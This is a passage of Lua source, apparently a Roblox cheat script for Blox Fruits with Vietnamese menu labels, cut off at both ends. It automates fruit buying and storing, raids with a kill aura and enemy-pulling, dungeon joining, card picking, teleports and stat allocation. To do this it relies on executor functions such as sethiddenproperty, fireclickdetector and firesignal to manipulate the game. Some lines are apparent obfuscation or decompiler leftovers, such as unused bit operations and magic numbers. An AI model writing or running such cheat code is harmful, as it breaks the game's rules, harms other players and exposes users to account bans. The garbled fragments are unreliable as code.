			Name = "Auto Buy Random Fruits",
			Description = "Tự động mua trái ác quỷ ngẫu nhiên",
			Default = false,
			Flag = "AutoBuyFruitsFlag",
			Callback = function(autoBuyFruits)
				_G.AutoBuyFruits = autoBuyFruits

				if not autoBuyFruits then
					return
				end

				task.spawn(function()
					while _G.AutoBuyFruits do
						pcall(function()
							replicated.Modules.Net["RF/GachaNetworkRF"]:InvokeServer({
								Context = "Purchase",
								BoxName = "ZiolesGacha",
							})
						end)
						task.wait(600)
					end
				end)
			end,
		})
		local thread2
		local v272

		local function v273()
			for _, v63 in ipairs({ plr.Backpack, plr.Character }) do
				if not v63 then
					continue
				end

				for _, child in ipairs(v63:GetChildren()) do
					if not child:FindFirstChild("EatRemote", true) then
						continue
					end

					local originalName = child:GetAttribute("OriginalName") or child.Name
					replicated.Remotes.CommF_:InvokeServer("StoreFruit", originalName, child)
					task.wait(0.5)

					if not _G.WebhookStoreFruit or child.Parent then
						continue
					end

					pcall(v272, originalName)
				end
			end
		end

		Players:AddToggle({
			Name = "Store Fruits",
			Description = "Cất trái ác quỷ",
			Default = false,
			Flag = "AutoStoreFruitFlag",
			Callback = function(autoStoreFruit)
				_G.AutoStoreFruit = autoStoreFruit

				if not autoStoreFruit then
					return
				end

				task.spawn(function()
					while _G.AutoStoreFruit do
						pcall(v273)
						task.wait(2)
					end
				end)
			end,
		})
		Players:AddToggle({
			FarmFlags = { "TweenFruit" },
			Name = "Auto Tween Fruits",
			Description = "Tự động di chuyển đến trái ác quỷ",
			Flag = "autotwfruits",
			Default = false,
			Callback = function(tweenFruit)
				_G.TweenFruit = tweenFruit
			end,
		})
		Players:AddSection("Raiding")
		local v274 = Players:AddParagraph("Raiding Status", "")
		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					if plr.PlayerGui.Main.Timer.Visible == true then
						v274:SetDesc("Raiding Statud : True")
					else
						v274:SetDesc("Raiding Statud : False")
					end
				end)
			end
		end)
		DungeonTables = {}
		v2 = require(replicated:WaitForChild("Raids"))

		for _, list in ipairs({ v2.raids, v2.advancedRaids }) do
			for _, item in ipairs(list) do
				table.insert(DungeonTables, item)
			end
		end

		if not table.find(DungeonTables, getgenv().Flags.SelectChip) then
			getgenv().Flags.SelectChip = nil
		end

		Players:AddDropdown({
			Name = "Select Chip",
			Options = DungeonTables,
			Multi = false,
			Flag = "SelectChip",
			Callback = function(selectChip)
				_G.SelectChip = selectChip
			end,
		})
		Players:AddToggle({
			Name = "Auto Select Dungeon Chip From Using Fruits",
			Description = "Chọn loại raid từ trái đang dùng",
			Default = false,
			Flag = "AutoSelectDungeon",
			Callback = function(autoSelectDungeon)
				_G.AutoSelectDungeon = autoSelectDungeon
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				if _G.AutoSelectDungeon then
					pcall(function()
						local match = plr.Data.DevilFruit.Value:match("([^%-: ]+)$")
						_G.SelectChip = "Ice"

						for _, selectChip in ipairs(DungeonTables) do
							if match == selectChip then
								_G.SelectChip = selectChip
								break
							end
						end
					end)
				end
			end
		end)
		Players:AddButton({
			Name = "Buy Dungeon Chips [Beli]",
			Description = "Mua chip bằng beli",
			Callback = function()
				if not GetBP("Special Microchip") then
					replicated.Remotes.CommF_:InvokeServer("RaidsNpc", "Select", _G.SelectChip)
				end
			end,
		})
		Players:AddToggle({
			Name = "Auto Buy Dungeon Chips [Devil Fruit]",
			Description = "Tự mua chip: raid thường dùng trái ≤1M; Dough/Phoenix dùng trái >1M và <2M.",
			Default = false,
			Flag = "AutoBuyChipFruit",
			Callback = function(auto_BuyChipFruit)
				_G.Auto_BuyChipFruit = auto_BuyChipFruit
			end,
		})
		task.spawn(function()
			while task.wait(1) do
				if _G.Auto_BuyChipFruit then
					pcall(function()
						if GetBP("Special Microchip") then
							return
						end

						local selectChip = _G.SelectChip
						local v64 = selectChip == "Dough" or selectChip == "Phoenix"
						local tools = {}

						for _, v65 in ipairs({ plr.Backpack, plr.Character }) do
							for _, tool in ipairs(v65:GetChildren()) do
								if not (tool:IsA("Tool") and string.find(tool.Name, "Fruit", 1, true) and tool:FindFirstChild("EatRemote", true)) then
									continue
								end

								tools[#tools + 1] = tool
							end
						end

						if #tools > 0 then
							if v64 then
								local v65 = replicated.Remotes.CommF_:InvokeServer("GetFruits", false)

								for _, v66 in ipairs(tools) do
									local originalName = v66:GetAttribute("OriginalName") or v66.Name
									local v67, v68, v69 = pairs(v65)
									local v70

									if type(v67) == "function" then
										v70 = v67
										v67 = v68
									else
										local metatable = getmetatable(v67)
										local v71 = type(metatable) == "table" and rawget(metatable, "__iter")

										if v71 then
											v70, v67, v69 = v71(v67)
										else
											v70 = next
											v69 = nil
										end
									end

									local price

									while true do
										local v71
										v69, v71 = v70(v67, v69)

										if v69 == nil then
											price = nil
											break
										end

										if v71.Name == originalName then
											price = tonumber(v71.Price)
											break
										end
									end

									if not price then
										return
									end

									if price <= 1000000 then
										return
									end

									if price >= 2000000 then
										return
									end
								end

								replicated.Remotes.CommF_:InvokeServer("RaidsNpc", "Select", selectChip)
							else
								replicated.Remotes.CommF_:InvokeServer("RaidsNpc", "Select", selectChip)
							end
						else
							for _, v65 in pairs(GetInventoryByType("Blox Fruit")) do
								if not (type(v65) == "table" and v65.Type == "Blox Fruit") then
									continue
								end

								local price = tonumber(v65.Price or v65.Value)
								local v66

								if price then
									v66 = v64 and price > 1000000 and price < 2000000

									if not v66 then
										local v67 = if v64 then not v64 else price > 0
										v66 = v67 and price <= 1000000
									end
								else
									v66 = price
								end

								if not v66 then
									continue
								end

								replicated.Remotes.CommF_:InvokeServer("LoadFruit", v65.Name)
								task.wait(0.5)

								if not _G.Auto_BuyChipFruit then
									return
								end

								if _G.SelectChip ~= selectChip then
									return
								end

								if GetBP("Special Microchip") then
									return
								end

								replicated.Remotes.CommF_:InvokeServer("RaidsNpc", "Select", selectChip)
								task.wait(0.5)

								if v64 then
									return
								end

								if GetBP("Special Microchip") then
									return
								end
							end
						end
					end)
				end
			end
		end)
		local v275 = {}

		local function v276()
			local names = {}

			for _, player in ipairs(ply:GetPlayers()) do
				if player ~= plr then
					table.insert(names, player.Name)
				end
			end

			return names
		end

		local v277 = Players:AddDropdown({
			Name = "Select Player Multi Raid",
			Options = v276(),
			MultiSelect = true,
			Default = {},
			Flag = "multi_raid_players",
			Callback = function(items)
				table.clear(v275)

				if type(items) ~= "table" then
					return
				end

				for k, item in pairs(items) do
					local v66

					if item == true then
						v66 = v275
						item = k
					elseif type(k) == "number" and type(item) == "string" then
						v66 = v275
					else
						continue
					end

					v66[item] = true
				end
			end,
		})
		Players:AddButton({
			Name = "Refresh Multi Raid Players",
			Callback = function()
				if not v277.Refresh then
					return
				end

				v277:Refresh(v276())
			end,
		})
		Players:AddToggle({
			Name = "Account Pick Slot Raid",
			Description = "Tự đứng vào pad trống",
			Default = false,
			Flag = "account_pick_slot_raid",
			Callback = function(accountPickSlotRaid)
				_G.AccountPickSlotRaid = accountPickSlotRaid
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoMultiRaid" },
			Name = "Auto Multi Raid",
			Description = "Chờ acc đã chọn ở Raid Summon, sau đó tự raid cùng nhau",
			Default = false,
			Flag = "auto_multi_raid",
			Callback = function(autoMultiRaid)
				_G.AutoMultiRaid = autoMultiRaid
			end,
		})

		local function v278()
			local circleIsland = World2 and workspace.Map.CircleIsland or World3 and workspace.Map["Boat Castle"]
			local vector3 = if World2
				then Vector3.new(-6556, 310, -4749.5068359375)
				else Vector3.new(-5017.40869140625, 314.84405517578125, -2823.0126953125)
			local v66 = 1e999
			local v67

			for _, child in ipairs(circleIsland:GetChildren()) do
				if child.Name ~= "RaidSummon2" then
					continue
				end

				local magnitude = (child:GetPivot().Position - vector3).Magnitude

				if not (magnitude < v66) then
					continue
				end

				v67 = child
				v66 = magnitude
			end

			return v67
		end

		local function v279()
			local v66 = v278()
			local parts = {}

			for _, childName in ipairs({ "Raid1", "Raid2", "Raid3" }) do
				local child = v66 and v66:FindFirstChild(childName)
				local part = child and child.FindFirstChild(child, World2 and "Color" or "Hitbox")

				if part and part:IsA("BasePart") then
					table.insert(parts, part)
				end
			end

			return parts
		end

		local function v280()
			for _, v66 in ipairs(v279()) do
				local v67, v68, v69 = ipairs(ply:GetPlayers())
				local v70

				if type(v67) == "function" then
					v70 = v67
					v67 = v68
				else
					local metatable = getmetatable(v67)
					local v71 = type(metatable) == "table" and rawget(metatable, "__iter")

					if v71 then
						v70, v67, v69 = v71(v67)
					else
						v70 = next
						v69 = nil
					end
				end

				local v71 = 0

				while true do
					local v72
					v69, v72 = v70(v67, v69)

					if v69 == nil then
						break
					end

					local humanoidRootPart = v72.Character and v72.Character:FindFirstChild("HumanoidRootPart")

					if humanoidRootPart and (humanoidRootPart.Position - v66.Position).Magnitude < 10 then
						v71 = 1
						break
					end
				end

				if v71 == 1 then
					continue
				end

				return v66
			end
		end

		local function v281(position)
			for _, v66 in ipairs(v279()) do
				if (position - v66.Position).Magnitude < 10 then
					return v66
				end
			end
		end

		local function v282(position): boolean
			local v66 = _G.AccountPickSlotRaid and v279()

			for childName in pairs(v275) do
				local child = ply:FindFirstChild(childName)
				local humanoidRootPart = child
					and child.Character
					and child.Character:FindFirstChild("HumanoidRootPart")

				if not humanoidRootPart then
					return false
				end

				local v67 = if v66 then not v66 else (humanoidRootPart.Position - position).Magnitude <= 30

				if v67 then
					continue
				end

				if not v66 then
					return false
				end

				if not v281(humanoidRootPart.Position) then
					return false
				end
			end

			return true
		end

		local v283 = 0
		Players:AddToggle({
			FarmFlags = { "Auto_StartRaid" },
			Name = "Auto Start Raid And Raid Full",
			Description = "Bắt đầu Raid Và Dùng Kill Aura",
			Default = false,
			Flag = "AutoStartRaid",
			Callback = function(auto_StartRaid)
				_G.Auto_StartRaid = auto_StartRaid
			end,
		})

		local function v284()
			local v66 = v15()
			local locations = workspace:FindFirstChild("_WorldOrigin")
				and workspace._WorldOrigin:FindFirstChild("Locations")

			if not (v66 and locations) then
				return nil, 0
			end

			local v67 = 1e999
			local v68 = 0
			local v69 = 0
			local v70

			for _, child in pairs(locations:GetChildren()) do
				local v71 = tonumber(string.match(child.Name, "Island (%d+)"))

				if not v71 then
					continue
				end

				local magnitude = (child.Position - v66.Position).Magnitude

				if magnitude < v67 then
					v68 = v71
					v67 = magnitude
				end

				if not (magnitude <= 2000 and v69 < v71) then
					continue
				end

				v70 = child
				v69 = v71
			end

			return v70, v68
		end

		local function v285()
			local v66 = v15()

			if not v66 then
				return nil
			end

			local v67 = 1000
			local v68

			for _, child in pairs(workspace.Enemies:GetChildren()) do
				if not (child:FindFirstChild("HumanoidRootPart") and child:FindFirstChild("Humanoid") and child.Humanoid.Health > 0) then
					continue
				end

				local magnitude = (child.HumanoidRootPart.Position - v66.Position).Magnitude

				if not (magnitude < v67) then
					continue
				end

				v68 = child
				v67 = magnitude
			end

			return v68
		end

		task.spawn(function()
			while task.wait(Sec or 0.1) do
				if _G.Auto_StartRaid or _G.AutoMultiRaid then
					pcall(function()
						local v66 = v15()

						if not v66 then
							return
						end

						local raidTimer = game.Players.LocalPlayer.PlayerGui.Main.TopHUDList.RaidTimer
						local v67, v68 = v284()

						if raidTimer.Visible or v67 ~= nil then
							v137 = tick()
							local v69 = v285()

							if v69 then
								while true do
									task.wait()

									if not (_G.Auto_StartRaid or _G.AutoMultiRaid) then
										break
									end

									v137 = tick()

									if v68 <= 3 then
										v6.Kill(v69, _G.Auto_StartRaid or _G.AutoMultiRaid)
										BringEnemy()
									else
										pcall(function()
											v69.Humanoid:ChangeState(15)
											sethiddenproperty(game.Players.LocalPlayer, "SimulationRadius", 2000)
										end)
									end

									if _G.Auto_StartRaid or _G.AutoMultiRaid then
										if not v69.Parent then
											return
										end

										if not v69:FindFirstChild("Humanoid") then
											return
										end

										if v69.Humanoid.Health <= 0 then
											return
										end
									else
										return
									end
								end
							else
								if not v67 then
									return
								end

								if not ((v67.Position - v66.Position).Magnitude > 150) then
									return
								end

								_tp(v67.CFrame * CFrame.new(0, 60, 0))
							end
						else
							local cframe = World2 and CFrame.new(-6556, 310, -4749.50684)
								or World3
								and CFrame.new(
									-5017.40869,
									314.844055,
									-2823.0127,
									-0.925743818,
									4.48217499e-8,
									-0.378151238,
									4.55503146e-9,
									1,
									1.07377559e-7,
									0.378151238,
									9.7681621e-8,
									-0.925743818
								)

							if not cframe then
								return
							end

							if not (_G.AutoMultiRaid or GetBP("Special Microchip")) then
								return
							end

							local v69 = _G.AutoMultiRaid and _G.AccountPickSlotRaid

							if v69 then
								v69 = v281(v66.Position) or v280()
							end

							local v70 = v69 and v69.CFrame * CFrame.new(0, -2, 0) or cframe

							if (v66.Position - v70.Position).Magnitude > 10 then
								_tp(v70)
							else
								if not GetBP("Special Microchip") then
									return
								end

								if _G.AutoMultiRaid and not v282(cframe.Position) then
									return
								end

								if not (tick() - v283 > 15) then
									return
								end

								local clickDetector = v278().Button.Main.ClickDetector
								fireclickdetector(clickDetector)
								v283 = tick()
							end
						end
					end)
				else
					task.wait(1)
				end
			end
		end)
		Players:AddToggle({
			Name = "Auto Awakening",
			Description = "Tự động thức tỉnh ( sau khi raid)",
			Default = false,
			Flag = "AutoAwakening",
			Callback = function(auto_Awakener)
				_G.Auto_Awakener = auto_Awakener
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_Awakener then
						return
					end

					replicated.Remotes.CommF_:InvokeServer("Awakener", "Check")
					replicated.Remotes.CommF_:InvokeServer("Awakener", "Awaken")
				end)
			end
		end)
		Players:AddSection("Dungeon Map")
		Players:AddButton({
			Name = "Teleport To Dungeons",
			Description = "Vào Dungeons Map",
			Callback = function()
				pcall(function()
					local ReplicatedStorage = game:GetService("ReplicatedStorage")
					ReplicatedStorage:WaitForChild("Modules"):WaitForChild("Net"):WaitForChild("RF/DungeonNPCNetworkFunction"):InvokeServer(
						"TeleportToDungeonHub",
						false
					)
				end)
			end,
		})

		local function v286()
			local ipairs = ipairs
			local Players2 = game:GetService("Players")
			local names = {}

			for _, player in ipairs(Players2:GetPlayers()) do
				if player ~= plr then
					table.insert(names, player.Name)
				end
			end

			return names
		end

		local v287 = Players:AddDropdown({
			Name = "Select Account Join",
			Options = v286(),
			Flag = "DungeonJoinAccount",
			Callback = function(dungeonJoinAccount)
				_G.DungeonJoinAccount = dungeonJoinAccount
			end,
		})
		Players:AddButton({
			Name = "Refresh Dungeon Players",
			Callback = function()
				v287:Refresh(v286())
			end,
		})

		if getgenv().Flags.DungeonDifficulty == "Hell" then
			getgenv().Flags.DungeonDifficulty = "Challenge"
		end

		Players:AddDropdown({
			Name = "Select Dungeon Difficulty",
			Options = { "Normal", "Hard", "Challenge" },
			Default = "Normal",
			Flag = "DungeonDifficulty",
			Callback = function(dungeonDifficulty)
				_G.DungeonDifficulty = dungeonDifficulty
			end,
		})
		Players:AddSlider({
			Name = "Min Player Start Dungeon",
			Min = 1,
			Max = 4,
			Default = 2,
			Flag = "DungeonMinPlayers",
			Callback = function(dungeonMinPlayers)
				_G.DungeonMinPlayers = dungeonMinPlayers
			end,
		})
		Players:AddToggle({
			Name = "Account Start Dungeon",
			Description = "Tự vào pad trống, chọn độ khó và mở Dungeon",
			Default = false,
			Flag = "DungeonAccountStart",
			Callback = function(dungeonAccountStart)
				_G.DungeonAccountStart = dungeonAccountStart
			end,
		})
		Players:AddToggle({
			FarmFlags = { "DungeonAutoJoin" },
			Name = "Auto Join Dungeon",
			Description = "Tự vào pad của tài khoản đã chọn",
			Default = false,
			Flag = "DungeonAutoJoin",
			Callback = function(dungeonAutoJoin)
				_G.DungeonAutoJoin = dungeonAutoJoin
			end,
		})
		task.spawn(function()
			while task.wait(0.5) do
				pcall(function()
					if not _G.DungeonAutoJoin then
						return
					end

					local map = workspace:FindFirstChild("Map")

					if not map then
						return
					end

					if map:FindFirstChild("Dungeon") then
						return
					end

					local simulationHub = map:FindFirstChild("Simulation Hub")
					local pads = simulationHub and simulationHub:FindFirstChild("Pads")

					if not pads then
						return
					end

					local dungeonQueueSettingsMenu = plr.PlayerGui:FindFirstChild("DungeonQueueSettingsMenu")

					if _G.DungeonAccountStart then
						local v67
						local v68
						local humanoidRootPart = plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")

						for _, child in ipairs(pads:GetChildren()) do
							local numPlayersOnPad = child:GetAttribute("NumPlayersOnPad") or 0
							local v69 = dungeonQueueSettingsMenu
								and dungeonQueueSettingsMenu.Enabled
								and numPlayersOnPad > 0
								and child:FindFirstChild("Pad")
								and humanoidRootPart

							if v69 then
								if v68 then
									v69 = (child.Pad.Position - humanoidRootPart.Position).Magnitude < (v68.Pad.Position - humanoidRootPart.Position).Magnitude
								else
									v69 = not v68
								end
							end

							if v69 then
								v68 = child
							elseif numPlayersOnPad == 0 and not v67 then
								v67 = child
							end
						end

						local v69 = v68 or v67

						if not v69 then
							return
						end

						if dungeonQueueSettingsMenu and dungeonQueueSettingsMenu.Enabled then
							local dungeonSettingsChanged = v69:FindFirstChild("DungeonSettingsChanged")

							if not dungeonSettingsChanged then
								return
							end

							dungeonSettingsChanged:FireServer("Difficulty", _G.DungeonDifficulty or "Normal")

							if not ((v69:GetAttribute("NumPlayersOnPad") or 0) >= (_G.DungeonMinPlayers or 2)) then
								return
							end

							dungeonSettingsChanged:FireServer("Start")
						else
							if not v69:FindFirstChild("Pad") then
								return
							end

							_tp(v69.Pad.CFrame * CFrame.new(0, 5, 0))
						end
					elseif dungeonQueueSettingsMenu and dungeonQueueSettingsMenu.Enabled then
						return
					else
						local Players2 = game:GetService("Players")
						local child = Players2:FindFirstChild(_G.DungeonJoinAccount or "")
						local humanoidRootPart = child
							and child.Character
							and child.Character:FindFirstChild("HumanoidRootPart")

						if not humanoidRootPart then
							return
						end

						_tp(humanoidRootPart.CFrame)
					end
				end)
			end
		end)
		v2 = _G
		v2.SelectedCards = v2.SelectedCards or {}
		Players:AddDropdown({
			Name = "Chọn thẻ",
			Description = "Chọn các thẻ muốn nhặt tự động",
			Options = {
				"Lifesteal",
				"All Cooldowns",
				"HYPER!",
				"Fruit M1 Speed",
				"Armor",
				"Sniper",
				"Sword",
				"Overflow",
				"Gun",
				"Melee",
				"Fruit",
				"Defense",
				"Fortress",
			},
			MultiSelect = true,
			Default = {},
			Flag = "card_selection",
			Callback = function(selectedCards)
				if type(selectedCards) == "table" then
					_G.SelectedCards = selectedCards
				else
					_G.SelectedCards = {}
				end
			end,
		})
		local v288 = false
		local v289

		function PickSelectedCards()
			local ExplorerBuffs = require(replicated.DungeonShared.ExplorerBuffs)
			local explorerBuffs = ExplorerBuffs.ExplorerBuffs
			local Localization = require(replicated.Localization)
			local textButtons = {}
			local textButtons2 = {}
			local v68 = {}

			for k, explorerBuff in pairs(explorerBuffs) do
				if not explorerBuff.DisplayName then
					continue
				end

				local v69 = explorerBuff.DisplayName:gsub("<.->", "")
				v68[v69] = k
				local success, result = pcall(Localization.translate, v69)

				if success and type(result) == "string" then
					v68[result:gsub("<.->", "")] = k
				end
			end

			local selectedCards = type(_G.SelectedCards) == "table" and _G.SelectedCards or {}
			local viewportSize = workspace.CurrentCamera.ViewportSize

			for _, child in ipairs(plr.PlayerGui:GetChildren()) do
				local instance = child:FindFirstChild("DisplayName", true)
				local buffDescription = child:FindFirstChild("BuffDescription", true)
				local textButton = child:FindFirstChildWhichIsA("TextButton", true)

				if not (instance and instance:IsA("TextLabel") and buffDescription and textButton) then
					continue
				end

				local v69 = instance
				local v70

				while true do
					if not instance or instance == plr.PlayerGui then
						v70 = true
						break
					end

					if
						instance:IsA("ScreenGui") and not instance.Enabled
						or instance:IsA("GuiObject") and not instance.Visible
					then
						v70 = false
						break
					end

					instance = instance.Parent
				end

				local v71 = v69.AbsolutePosition + v69.AbsoluteSize / 2
				local v72 = v68[v69.Text:gsub("<.->", "")]
				local v73 = v72
					and (v72:find("ZCooldown") or v72:find("XCooldown") or v72:find("CCooldown") or v72:find("VCooldown"))

				if not (v70 and v71.X >= 0 and v71.X < viewportSize.X and v71.Y >= 0) then
					continue
				end

				if not (v71.Y < viewportSize.Y) or not v72 or v73 then
					continue
				end

				textButtons[v72] = textButton
				textButtons2[#textButtons2 + 1] = textButton
			end

			for _, selectedCard in ipairs(selectedCards) do
				local v69 = v68[tostring(selectedCard):gsub("<.->", "")]

				if v69 and textButtons[v69] then
					pcall(firesignal, textButtons[v69].Activated)
					return
				end
			end

			if not (#textButtons2 > 0) then
				return
			end

			pcall(firesignal, textButtons2[math.random(1, #textButtons2)].Activated)
		end

		function AutoPickCardsLoop()
			while v288 do
				pcall(function()
					PickSelectedCards()
				end)
				task.wait(0.5)
			end
		end

		Players:AddToggle({
			Name = "Tự động nhặt thẻ",
			Description = "Ưu tiên thẻ đã chọn, không có thì chọn ngẫu nhiên một thẻ hợp lệ",
			Default = false,
			Flag = "AutoPickDungeonCards",
			Callback = function(p)
				v288 = p

				if p then
					task.spawn(AutoPickCardsLoop)

					if v289 then
						v289:Disconnect()
					end

					local Players2 = game:GetService("Players")
					v289 = Players2.LocalPlayer.PlayerGui.ChildAdded:Connect(function(child)
						if child.Name ~= "ScreenGui" then
							return
						end

						if not v288 then
							return
						end

						task.wait(Sec)
						pcall(function()
							PickSelectedCards()
						end)
					end)
				else
					if not v289 then
						return
					end

					v289:Disconnect()
					v289 = nil
				end
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoFarmraidnew" },
			Name = "Auto Raid Dungeon",
			Description = "Tự Động Farm + Qua Cửa",
			Default = false,
			Flag = "raidnew",
			Callback = function(autoFarmraidnew)
				_G.AutoFarmraidnew = autoFarmraidnew
			end,
		})

		local function v290(child, humanoidRootPart)
			local v68
			local v69
			local v70

			for _, child2 in ipairs(workspace.Enemies:GetChildren()) do
				local humanoid = child2:FindFirstChild("Humanoid")
				local humanoidRootPart2 = child2:FindFirstChild("HumanoidRootPart")

				if not (humanoid and humanoidRootPart2 and humanoid.Health > 0 and child2.Name ~= "Blank Buddy") then
					continue
				end

				if not v150(child, humanoidRootPart2.Position) then
					continue
				end

				local magnitude = (humanoidRootPart2.Position - humanoidRootPart.Position).Magnitude

				if child2.Name == "PropHitboxPlaceholder" then
					if not v68 then
						v68 = child2
					end
				elseif not v69 or magnitude < v69 then
					v70 = child2
					v69 = magnitude
				end
			end

			return if not v68 then v70 else v68
		end

		local function v291()
			local explorerGUID = plr:GetAttribute("ExplorerGUID")
			local child = explorerGUID and replicated:FindFirstChild(explorerGUID, true)

			if not child then
				return nil, nil
			end

			return tonumber(child:GetAttribute("FloorId")), tonumber(child:GetAttribute("CurrentExploredLevel"))
		end

		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.AutoFarmraidnew then
						return
					end

					local dungeon = workspace.Map:FindFirstChild("Dungeon")
					local character = plr.Character
					local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
					local humanoid = character and character:FindFirstChildOfClass("Humanoid")

					if not humanoid then
						return
					end

					if humanoid.Health <= 0 then
						return
					end

					local v68 = v291()
					local child = dungeon and v68 and dungeon:FindFirstChild(tostring(v68))
					local entranceTeleporter = child and child:FindFirstChild("EntranceTeleporter")

					if not child then
						return
					end

					if not humanoidRootPart then
						return
					end

					if not entranceTeleporter then
						return
					end

					if not entranceTeleporter:FindFirstChild("Root") then
						return
					end

					local v69 = v290(child, humanoidRootPart)

					if v69 then
						while _G.AutoFarmraidnew do
							if not v69.Parent then
								return
							end

							task.wait()
							local character2 = plr.Character
							local humanoid2 = character2 and character2:FindFirstChildOfClass("Humanoid")
							local humanoidRootPart2 = character2 and character2:FindFirstChild("HumanoidRootPart")

							if not humanoid2 then
								return
							end

							if humanoid2.Health <= 0 then
								return
							end

							if v291() ~= v68 then
								return
							end

							v69 = humanoidRootPart2 and v290(child, humanoidRootPart2)

							if not v69 then
								return
							end

							local humanoid3 = v69:FindFirstChild("Humanoid")

							if not humanoid3 then
								return
							end

							if humanoid3.Health <= 0 then
								return
							end

							v6.Kill(v69, true)
							BringEnemy()
						end
					else
						task.wait(1)

						if v290(child, humanoidRootPart) then
							return
						end

						local exitTeleporter = child:FindFirstChild("ExitTeleporter")
						local exitTeleporterRoot = exitTeleporter and exitTeleporter:FindFirstChild("Root")

						if not exitTeleporterRoot then
							return
						end

						if (exitTeleporterRoot.Position - humanoidRootPart.Position).Magnitude > 15 then
							_tp(exitTeleporterRoot.CFrame * CFrame.new(0, 5, 0))
						else
							task.wait(3)
						end
					end
				end)
			end
		end)
		Players = v32:MakeTab({ Title = "Teleport Island", Icon = "locate" })
		Players:AddSection("Travel - Worlds")
		Players:AddButton({
			Name = "Teleport to Sea 1",
			Description = "Về Sea 1",
			Callback = function()
				replicated.Remotes.CommF_:InvokeServer("TravelMain")
			end,
		})
		Players:AddButton({
			Name = "Teleport to Sea 2",
			Description = "Về Sea 2",
			Callback = function()
				replicated.Remotes.CommF_:InvokeServer("TravelDressrosa")
			end,
		})
		Players:AddButton({
			Name = "Teleport to Sea 3",
			Description = "Về Sea 3",
			Callback = function()
				replicated.Remotes.CommF_:InvokeServer("TravelZou")
			end,
		})
		Players:AddSection("Travel - Island")
		local v292 = {}

		if World1 then
			for _, child in ipairs(workspace._WorldOrigin.Locations:GetChildren()) do
				v292[child.Name] = child.CFrame
			end
		elseif World2 then
			v292 = {
				["First Spot"] = CFrame.new(82.9490662, 18.0710983, 2834.98779),
				["Kingdom of Rose"] = game.Workspace._WorldOrigin.Locations["Kingdom of Rose"].CFrame,
				["Dark Ares"] = game.Workspace._WorldOrigin.Locations["Dark Arena"].CFrame,
				["Flamingo Mansion"] = CFrame.new(-390.096313, 331.886475, 673.464966),
				["Flamingo Room"] = CFrame.new(2302.19019, 15.1778421, 663.811035),
				["Green bit"] = CFrame.new(-2372.14697, 72.9919434, -3166.51416),
				Cafe = CFrame.new(-385.250916, 73.0458984, 297.388397),
			}
			v2 = callback2 % 4294967296
			v2 = v2 ~= v2 and 0 or v2 - v2 % 1
			bit32.band(v2, 4294967295)
			v292.Factroy = CFrame.new(430.42569, 210.019623, -432.504791)
			v292.Colosseum = CFrame.new(-1836.58191, 44.5890656, 1360.30652)
			v292["Ghost Island"] = CFrame.new(-5571.84424, 195.182297, -795.432922)
			v292["Ghost Island 2nd"] = CFrame.new(-5931.77979, 5.19706631, -1189.6908)
			v292["Snow Mountain"] = CFrame.new(1384.68298, 453.569031, -4990.09766)
			v292["Hot and Cold"] = CFrame.new(-6026.96484, 14.7461271, -5071.96338)
			v292["Magma Side"] = CFrame.new(-5478.39209, 15.9775667, -5246.9126)
			v292["Cursed Ship"] = CFrame.new(902.059143, 124.752518, 33071.8125)
			v292["Frosted Island"] = CFrame.new(5400.40381, 28.21698, -6236.99219)
			v292["Forgotten Island"] = CFrame.new(-3043.31543, 238.881271, -10191.5791)
			v292["Usoapp Island"] = CFrame.new(4748.78857, 8.35370827, 2849.57959)
			v292["Raids Low"] = CFrame.new(-5554.95313, 329.075623, -5930.31396)
			v292.Minisky = CFrame.new(-260.358917, 49325.7031, -35259.3008)
			v56 = 657956238
		elseif World3 then
			v292 = {
				["Port Town"] = CFrame.new(-287, 30, 5388),
				["Hydar Island"] = CFrame.new(3399.32, 72.41, 1573),
				["Room Enma/Yama & Secret Temple"] = CFrame.new(5247, 7, 1097),
				["House Hydar Island"] = CFrame.new(5245, 602, 251),
				["Great Tree"] = CFrame.new(2443, 36, -6573),
				["Castle on the sea"] = CFrame.new(-5500, 314, -2855),
				Mansion = CFrame.new(-12548, 337, -7481),
				["Floating Turtle"] = CFrame.new(-10016, 332, -8326),
				["Haunted Castle"] = CFrame.new(-9509.34961, 142.130661, 5535.16309),
				["Peanut Island"] = CFrame.new(-2131, 38, -10106),
				["Ice Cream Island"] = CFrame.new(-950, 59, -10907),
				CakeLoaf = CFrame.new(-1762, 38, -11878),
				Tiki = CFrame.new(-16204.0810546875, 9.0863618850708, 479.2259521484375),
			}
			v56 = 657956238
		end

		v2 = 3637011063
		v3 = {}

		for k in pairs(v292) do
			table.insert(v3, k)
		end

		Players:AddDropdown({
			Name = "Select Travelling",
			Options = v3,
			Multi = false,
			Flag = "SelectTravel",
			Callback = function(island)
				_G.Island = island
			end,
		})
		Players:AddToggle({
			FarmFlags = { "Teleport" },
			Name = "Auto Travel",
			Description = "Tự động di chuyển đến đảo đã chọn",
			Default = false,
			Flag = "AutoTravel",
			Callback = function(teleport)
				_G.Teleport = teleport
			end,
		})
		task.spawn(function()
			while task.wait(0.25) do
				local v69 = _G.Teleport and v292[_G.Island]

				if v69 then
					_tp(v69)
				end
			end
		end)
		Players = v32:MakeTab({ Title = "Stats", Icon = "signal" })
		Players:AddSection("Stats Configuration")
		Players:AddSlider({
			Name = "Stats Value",
			Description = "Chọn số điểm cần cộng cho kỹ năng",
			Default = 1,
			Min = 0,
			Max = 1000,
			Rounding = 1,
			Callback = function(p)
				pSats = p
			end,
		})
		Players:AddToggle({
			Name = "Auto Melee",
			Description = "",
			Default = false,
			Flag = "AutoMelee",
			Callback = function(auto_Melee)
				_G.Auto_Melee = auto_Melee
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_Melee then
						return
					end

					statsSetings("Melee", pSats)
				end)
			end
		end)
		Players:AddToggle({
			Name = "Auto Swords",
			Description = "",
			Default = false,
			Flag = "AutoSwords",
			Callback = function(auto_Sword)
				_G.Auto_Sword = auto_Sword
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_Sword then
						return
					end

					statsSetings("Sword", pSats)
				end)
			end
		end)
		Players:AddToggle({
			Name = "Auto Gun",
			Description = "",
			Default = false,
			Flag = "AutoGun",
			Callback = function(auto_Gun)
